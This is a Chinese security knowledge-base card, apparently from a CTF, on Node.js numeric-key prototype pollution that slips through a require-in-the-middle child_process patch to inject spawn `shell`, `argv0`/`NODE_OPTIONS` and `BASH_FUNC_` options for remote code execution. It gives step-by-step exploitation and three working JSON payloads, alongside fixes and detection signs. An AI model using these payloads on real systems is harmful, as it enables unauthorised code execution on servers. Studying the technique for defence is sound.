---
id: web-nodejs-proto-numeric-key-childprocess-options-injection-rce
title: Node 原型链数字键污染穿透 require-in-the-middle 子进程补丁：args[pos] 继承取到 options，shell/argv0/env 注入 RCE
type: scenario
domain: web
path: web/nodejs/prototype-pollution
technique: nodejs-proto-numeric-key-childprocess-options-injection
tags:
- nodejs
- prototype-pollution
- child-process
- rce
- shell
- argv0
- node-options
- bash-func
- express
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1156
  verified_at: '2026-12-13T12:49:18+08:00'
  notes: 已对照原文源码与关键截图核对：Reportcache双层写入污染Object.prototype数字键、require-in-the-middle补丁args[pos]原型链取值、shell/argv0+NODE_OPTIONS/BASH_FUNC三条RCE及回显均一致
url: /docs/web/nodejs/prototype-pollution/web-nodejs-proto-numeric-key-childprocess-options-injection-rce/
draft: false
kb_aliases:
- __proto__ 数字键污染
- child_process options 注入
- spawn shell 选项 RCE
- argv0 NODE_OPTIONS cmdline
- BASH_FUNC 环境变量注入
- require-in-the-middle 补丁绕过
- Reportcache 原型污染
---

# 一句话结论

Express 的 `/report` 处理器执行 `Reportcache[user][date] = reportmessage`，对 `user="__proto__"` 会写到 `Object.prototype[date]`；当 date 取数字字符串（如 `"2"`）时，污染的是 `Object.prototype["2"]`。业务用 `require-in-the-middle` 代理了 `child_process`，补丁里 `args[pos]`（pos 为参数个数）的取值会沿数组原型链拿到这个被污染的对象，再把 `shell`/`argv0`/`env` 拷进 `options` 传给 `spawn`——由此可让 `spawn('whoami')` 变成执行 `/readflag`、借 `argv0`+`NODE_OPTIONS=--require /proc/self/cmdline` 执行任意 JS，或用 `BASH_FUNC_whoami%%` 劫持 bash 函数，三条路都能 RCE。

# 原理

- **写入点**：`Reportcache = {}` 是普通对象。`Reportcache["__proto__"]` 不是未定义（返回 `Object.prototype`），所以 `if (Reportcache[user] === undefined)` 的判断不会拦住；下一句 `Reportcache[user][date] = reportmessage` 等价于 `Object.prototype[date] = reportmessage`。date 为 `"2"` 时，`Object.prototype["2"]` 被写成攻击者对象（数字字符串键同样能沿原型链访问）。
- **子进程补丁**：业务用 `require-in-the-middle` hook 了 `child_process`，把 `execFile/fork/spawn/spawnSync/...` 换成 Proxy，统一经 `patchOptions(hasArgs)` 处理参数。`apply(target, thisArg, args)` 中 `pos = 1`；对 `spawn('whoami', [])`，`hasArgs && Array.isArray(args[1])` 成立使 `pos` 变成 2；随后代码检查 `typeof args[pos] === 'object' && args[pos] !== null`。
- **关键盲点**：`args.length` 是 2，但 `args[2]` 是一次属性查找——数组自身没有下标 2 的元素时，会沿 `Array.prototype → Object.prototype` 找到被污染的 `Object.prototype["2"]`。补丁把 `args[pos]` 当作“调用方传入的 options”处理：`args[pos] = prototypelessSpawnOpts(args[pos])`，即 `Object.assign(Object.create(null), 污染对象)` 复制其 `shell`/`argv0`/`env` 等自有属性，并 `Object.assign(Object.create(null), obj.env || process.env)` 复制环境变量。补丁本意是用 null 原型阻止继承污染，但污染在“读取 args[pos]”这一步已经进入参数，后续再 null 原型化已无意义。
- **RCE 三条路**：
  1. `shell: "/readflag"`：`spawn(command, [], {shell:"/readflag"})` 让 Node 用指定程序当 shell 执行 `command`，业务路由 `/VanZY_s_T3st` 的 `whoami` 就变成调用 `/readflag`，stdout 直接回显。
  2. `shell: "/proc/self/exe"` + `argv0: "<JS 代码>//"` + `env.NODE_OPTIONS: "--require /proc/self/cmdline"`：用 Node 自身当 shell 生成子进程，`argv0` 会出现在内核记录的 `/proc/self/cmdline`；`NODE_OPTIONS=--require /proc/self/cmdline` 让新 Node 进程把命令行内容当模块加载，JS 末尾用 `//` 注释掉后续 argv，从而执行任意 Node 代码（如反弹 shell）。
  3. `shell: "/bin/bash"` + `env: {"BASH_FUNC_whoami%%": "() { /readflag;}"}`：bash 从环境导入导出的函数定义，执行 `whoami` 时实际运行函数体 `/readflag`。
- **为什么成立**：在 JS 里“数组越界下标”并不返回 undefined，而是继续沿原型链查找；任何把 `args[i]`/`options[key]` 当作用户参数直接消费、且只防 `__proto__`（或只在拷贝后 null 原型化）的补丁，都可能被数字键原型污染穿透。

# 触发条件

- Express/Node 应用存在把顶层键直接当对象下标写入的接口（如 `cache[user][date] = value`），且不拦截 `__proto__`/`constructor`。
- `child_process` 被 `require-in-the-middle` 或类似库包装，补丁按 `args[pos]` 读取可选 options 参数。
- 业务存在调用 `spawn/execFile/fork` 且命令/参数部分可控或固定（如固定 `whoami`），作为触发点。
- 污染对象需包含目标选项：`shell`（字符串程序路径）、`argv0`、`env`（含 `NODE_OPTIONS` 或 `BASH_FUNC_*%%`）。
- 目标容器内有对应的执行目标（如 `/readflag`、Node 可执行文件、bash）。

# 利用步骤

1. **找写入点**：审计以用户输入作对象键、再写二层属性的代码（报告缓存、配置合并、字典赋值），确认 `user="__proto__"` 能落到 `Object.prototype`。
2. **确定可穿透的 options 位置**：看 `child_process` 补丁的 `patchOptions` 逻辑，计算目标调用（如 `spawn('whoami', [])`）里 `pos` 的最终值（本例为 2），用该数字字符串作为污染键。
3. **投毒**：`POST /report`，body `{"user":"__proto__","date":"2","reportmessage":{...}}`，reportmessage 里放 `shell`/`argv0`/`env`。
4. **触发**：访问调用子进程的路由（如 `/VanZY_s_T3st`），观察 stdout 或外带通道。
5. **按需选择载荷**：直接读文件用 `shell=/readflag`；要反弹 shell 用 `shell=/proc/self/exe` + `argv0=<JS>//` + `env.NODE_OPTIONS=--require /proc/self/cmdline`；bash 场景用 `shell=/bin/bash` + `BASH_FUNC_<cmd>%%`。
6. **验证**：检查子进程命令行、`/proc/<pid>/environ`、监听端口回连或命令输出。

# PoC

```json
// 载荷 1：shell 直接指向目标程序，spawn('whoami') 变成执行 /readflag
{"user":"__proto__","date":"2","reportmessage":{"shell":"/readflag"}}
```

```json
// 载荷 2：Node 自身当 shell，argv0 带 JS，NODE_OPTIONS 加载 /proc/self/cmdline
{"user":"__proto__","date":"2","reportmessage":{
  "shell":"/proc/self/exe",
  "argv0":"console.log(require('child_process').execSync('id').toString())//",
  "env":{"NODE_OPTIONS":"--require /proc/self/cmdline"}
}}
```

```json
// 载荷 3：bash 导出函数劫持，执行 whoami 时运行函数体
{"user":"__proto__","date":"2","reportmessage":{
  "shell":"/bin/bash",
  "env":{"BASH_FUNC_whoami%%":"() { /readflag;}"}
}}
```

```javascript
// 补丁侧被穿透的关键逻辑（示意）
function apply(target, thisArg, args) {
  var pos = 1;
  if (pos === args.length) { args[pos] = opts(); }
  else if (pos < args.length) {
    if (hasArgs && (Array.isArray(args[pos]) || args[pos] == null)) pos++;
    // args.length 可能仍是 2，但 args[2] 沿原型链拿到 Object.prototype["2"]
    if (typeof args[pos] === 'object' && args[pos] !== null) {
      args[pos] = opts(args[pos]);   // 复制 shell/argv0/env
    }
  }
  return target.apply(thisArg, args);
}
```

# 变体与关联

- 同族原型链污染 RCE：[[web-nodejs-prototype-pollution-node-options-preload-rce]]（污染 `Object.prototype.NODE_OPTIONS` 让 `spawn('node')` 预加载文件）、[[web-nodejs-prototype-pollution-node-options-require-flag]]、[[web-nodejs-prototype-pollution-forin-inherited-command-exec]]（继承键被 for...in 枚举后 exec）——本卡增量是“数字键 + `args[pos]` 原型查找”穿透补丁，以及 `argv0`/`BASH_FUNC` 两种环境注入变体。
- 污染入口变体：`constructor.prototype`、`__proto__` 被过滤时的 `constructor[prototype]`；二层写入也可换成 `merge`/`set` 类库。
- 子进程选项变体：`shell` 可为任意可执行文件；`argv0` + `NODE_OPTIONS` 还可用 `--require` 指向攻击者可控文件；`BASH_FUNC_*%%` 需要 bash 作为 shell。
- 边界：`user`/`date` 有 `__proto__` 黑名单、用 `Object.create(null)` 存缓存、补丁在读取 `args[pos]` 前就用 `Object.prototype.hasOwnProperty` 校验、或 Node 禁用 `NODE_OPTIONS`（`--disallow-code-generation-from-strings` 等）时，对应路径失效。

# 检测与防御

- 修复：缓存/字典用 `Map` 或 `Object.create(null)`；写入前拒绝 `__proto__`、`constructor`、`prototype` 及纯数字键的异常来源；子进程补丁在读取可选参数时用 `Object.prototype.hasOwnProperty.call(args, pos)` 判断，而不是直接 `args[pos]`。
- 加固：`child_process` 调用固定白名单命令与参数，避免使用 `shell` 选项；启动参数禁用 `NODE_OPTIONS` 或限制其可用模块；对 `spawn` 的 options 做字段白名单（只允许 env 中已知键）。
- 检测：请求体出现 `"__proto__"`、`"constructor"`、数字键对象；进程命令行出现异常 `argv0`/`-c` 组合；环境变量出现 `NODE_OPTIONS`/`BASH_FUNC_`；子进程树异常。
- 响应：清理被污染进程（重启）、轮换凭据、审计该接口历史写入。
